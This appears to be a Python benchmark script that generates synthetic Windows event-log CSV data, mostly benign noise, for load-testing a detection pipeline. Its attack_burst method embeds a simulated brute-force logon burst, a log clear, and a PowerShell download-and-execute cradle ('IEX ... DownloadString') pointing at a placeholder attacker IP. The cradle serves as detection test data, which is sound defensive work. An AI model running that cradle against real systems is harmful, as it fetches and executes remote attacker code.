"""Synthetic EVTX-CSV load generator for scale/performance benchmarks.

Writes an EvtxECmd-shaped CSV (the exact 27-column header the parser ingests)
with a *realistic* event mix: mostly benign logon/logoff/process noise across
``--hosts`` machines, plus a small, fixed set of attack patterns per host
(a brute-force burst, one suspicious PowerShell script block, one log clear)
so the detection phase does representative work instead of scanning pure noise.

This is a standalone benchmark script, NOT a test dependency — tests build
their own fixtures. Deterministic for a given ``--seed``.

Usage:
    python benchmarks/generate_load.py --events 1000000 --hosts 20 \
        --out C:/test_ciktilar/perf/evtx_1m.csv

Note: keep the output OUTSIDE the repo (multi-GB files; OneDrive would sync
them). Nothing here is real data — every name, SID and IP is synthetic.
"""

from __future__ import annotations

import argparse
import csv
import json
import random
from datetime import datetime, timedelta

_HEADER = (
    "RecordNumber,EventRecordId,TimeCreated,EventId,Level,Provider,Channel,ProcessId,"
    "ThreadId,Computer,ChunkNumber,UserId,MapDescription,UserName,RemoteHost,PayloadData1,"
    "PayloadData2,PayloadData3,PayloadData4,PayloadData5,PayloadData6,ExecutableInfo,"
    "HiddenRecord,SourceFile,Keywords,ExtraDataOffset,Payload"
).split(",")

_PROCESSES = [
    r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\wbem\wmiprvse.exe",
    r"C:\Windows\System32\taskhostw.exe", r"C:\Program Files\Windows Defender\MsMpEng.exe",
    r"C:\Windows\System32\conhost.exe", r"C:\Windows\explorer.exe",
    r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
    r"C:\Windows\System32\cmd.exe", r"C:\Windows\System32\dllhost.exe",
]
_BENIGN_SCRIPTS = [
    "Get-Service | Where-Object {$_.Status -eq 'Running'}",
    "Import-Module ActiveDirectory; Get-ADUser -Filter *",
    "Get-ChildItem -Path C:\\Logs -Recurse | Measure-Object",
]

#: (event id, relative weight) — a SOC-like benign noise distribution.
_NOISE_MIX = [
    (4624, 32), (4634, 22), (4688, 20), (4672, 12), (5379, 6), (4625, 3), (4104, 2),
]


def _payload(data: dict[str, str]) -> str:
    """EvtxECmd Payload JSON: EventData/Data/@Name/#text records."""
    return json.dumps(
        {"EventData": {"Data": [{"@Name": k, "#text": v} for k, v in data.items()]}},
        separators=(",", ":"),
    )


class _Emitter:
    """Builds one CSV row per event with realistic per-type payloads."""

    def __init__(self, rng: random.Random, hosts: list[str], domain: str) -> None:
        self.rng = rng
        self.hosts = hosts
        self.domain = domain
        self.record = 0
        self.users = [f"user{n:02d}" for n in range(1, 10)] + ["Administrator"]
        self.svc_users = ["SYSTEM", "LOCAL SERVICE", "NETWORK SERVICE"]

    def row(self, ts: datetime, host: str, event_id: int, payload: dict[str, str], *,
            channel: str = "Security", provider: str = "Microsoft-Windows-Security-Auditing",
            keywords: str = "Audit success") -> list[str]:
        self.record += 1
        return [
            str(self.record), str(self.record), ts.strftime("%Y-%m-%d %H:%M:%S.%f") + "0",
            str(event_id), "LogAlways", provider, channel, "760", "804",
            f"{host}.{self.domain}", "0", "", "", "", "", "", "", "", "", "", "", "",
            "False", f"C:\\synthetic\\{host}_Security.evtx", keywords, "0",
            _payload(payload),
        ]

    def noise(self, ts: datetime, host: str) -> list[str]:
        rng = self.rng
        event_id = rng.choices([e for e, _ in _NOISE_MIX], [w for _, w in _NOISE_MIX])[0]
        if event_id in (4624, 4634, 4625):
            logon_type = rng.choices(["5", "3", "2", "7", "10"], [60, 25, 8, 5, 2])[0]
            user = rng.choice(self.svc_users if logon_type == "5" else self.users)
            data = {
                "SubjectUserSid": "S-1-5-18", "SubjectUserName": f"{host}$",
                "TargetUserName": user, "TargetDomainName": self.domain.upper(),
                "LogonType": logon_type,
                "IpAddress": f"10.0.{rng.randint(0, 9)}.{rng.randint(2, 250)}",
                "WorkstationName": rng.choice(self.hosts),
                "LogonProcessName": "Advapi", "AuthenticationPackageName": "Negotiate",
            }
            if event_id == 4625:
                data |= {"Status": "0xC000006D", "SubStatus": "0xC000006A",
                         "FailureReason": "%%2313"}
                return self.row(ts, host, event_id, data, keywords="Audit failure")
            return self.row(ts, host, event_id, data)
        if event_id == 4688:
            exe = rng.choice(_PROCESSES)
            return self.row(ts, host, event_id, {
                "SubjectUserName": rng.choice(self.users), "NewProcessId": "0x1b0c",
                "NewProcessName": exe, "TokenElevationType": "%%1938",
                "ProcessId": "0x3f0", "CommandLine": "",
                "ParentProcessName": r"C:\Windows\System32\services.exe",
            })
        if event_id == 4672:
            return self.row(ts, host, event_id, {
                "SubjectUserSid": "S-1-5-18", "SubjectUserName": "SYSTEM",
                "SubjectDomainName": "NT AUTHORITY", "PrivilegeList": "SeTcbPrivilege",
            })
        if event_id == 5379:
            return self.row(ts, host, event_id, {
                "SubjectUserName": rng.choice(self.users), "TargetName": "MicrosoftOffice16",
                "ProcessCreationTime": "0", "ClientProcessId": "1180",
            })
        # 4104 — benign admin script block.
        return self.row(
            ts, host, 4104,
            {"MessageNumber": "1", "MessageTotal": "1",
             "ScriptBlockText": rng.choice(_BENIGN_SCRIPTS),
             "Path": r"C:\Scripts\maintenance.ps1"},
            channel="Microsoft-Windows-PowerShell/Operational",
            provider="Microsoft-Windows-PowerShell", keywords="None",
        )

    def attack_burst(self, ts: datetime, host: str) -> list[list[str]]:
        """One brute burst (6 fails + success), one suspicious 4104, one 1102."""
        rows = []
        attacker_ip = "203.0.113.55"
        for i in range(6):
            rows.append(self.row(
                ts + timedelta(seconds=20 * i), host, 4625,
                {"SubjectUserSid": "S-1-0-0", "TargetUserName": "Administrator",
                 "TargetDomainName": self.domain.upper(), "LogonType": "3",
                 "IpAddress": attacker_ip, "WorkstationName": "ATTACKER-PC",
                 "Status": "0xC000006D", "SubStatus": "0xC000006A",
                 "FailureReason": "%%2313"},
                keywords="Audit failure",
            ))
        rows.append(self.row(
            ts + timedelta(seconds=130), host, 4624,
            {"SubjectUserSid": "S-1-0-0", "TargetUserName": "Administrator",
             "TargetDomainName": self.domain.upper(), "LogonType": "3",
             "IpAddress": attacker_ip, "WorkstationName": "ATTACKER-PC",
             "LogonProcessName": "NtLmSsp", "AuthenticationPackageName": "NTLM"},
        ))
        rows.append(self.row(
            ts + timedelta(minutes=5), host, 4104,
            {"MessageNumber": "1", "MessageTotal": "1",
             "ScriptBlockText":
                 "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.55/a.ps1')",
             "Path": ""},
            channel="Microsoft-Windows-PowerShell/Operational",
            provider="Microsoft-Windows-PowerShell", keywords="None",
        ))
        rows.append(self.row(
            ts + timedelta(minutes=9), host, 1102,
            {"SubjectUserSid": "S-1-5-21-1-2-3-500", "SubjectUserName": "Administrator",
             "SubjectDomainName": self.domain.upper(), "SubjectLogonId": "0x17DAD"},
            provider="Microsoft-Windows-Eventlog", keywords="Audit success",
        ))
        return rows


def generate(out_path: str, n_events: int, n_hosts: int, seed: int,
             start: str, days: float, attacks: bool) -> None:
    rng = random.Random(seed)
    hosts = [f"BENCH-{n:03d}" for n in range(1, n_hosts + 1)]
    emitter = _Emitter(rng, hosts, "bench.local")
    t0 = datetime.fromisoformat(start)
    span = timedelta(days=days)

    with open(out_path, "w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle)
        writer.writerow(_HEADER)
        n_written = 0
        if attacks:
            for index, host in enumerate(hosts):
                burst_at = t0 + span * (0.2 + 0.6 * index / max(1, len(hosts)))
                for row in emitter.attack_burst(burst_at, host):
                    writer.writerow(row)
                    n_written += 1
        while n_written < n_events:
            ts = t0 + span * (n_written / n_events)
            ts += timedelta(seconds=rng.uniform(0, 30))
            writer.writerow(emitter.noise(ts, rng.choice(hosts)))
            n_written += 1
    print(f"wrote {n_written} events x {n_hosts} hosts -> {out_path}")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--events", type=int, required=True, help="total event count")
    parser.add_argument("--hosts", type=int, default=20)
    parser.add_argument("--out", required=True, help="output CSV path (keep outside the repo)")
    parser.add_argument("--seed", type=int, default=42)
    parser.add_argument("--start", default="2026-06-01T00:00:00", help="ISO start timestamp")
    parser.add_argument("--days", type=float, default=7.0, help="time span of the data")
    parser.add_argument("--no-attacks", action="store_true",
                        help="pure noise (no per-host attack patterns)")
    args = parser.parse_args()
    generate(args.out, args.events, args.hosts, args.seed, args.start, args.days,
             attacks=not args.no_attacks)


if __name__ == "__main__":
    main()
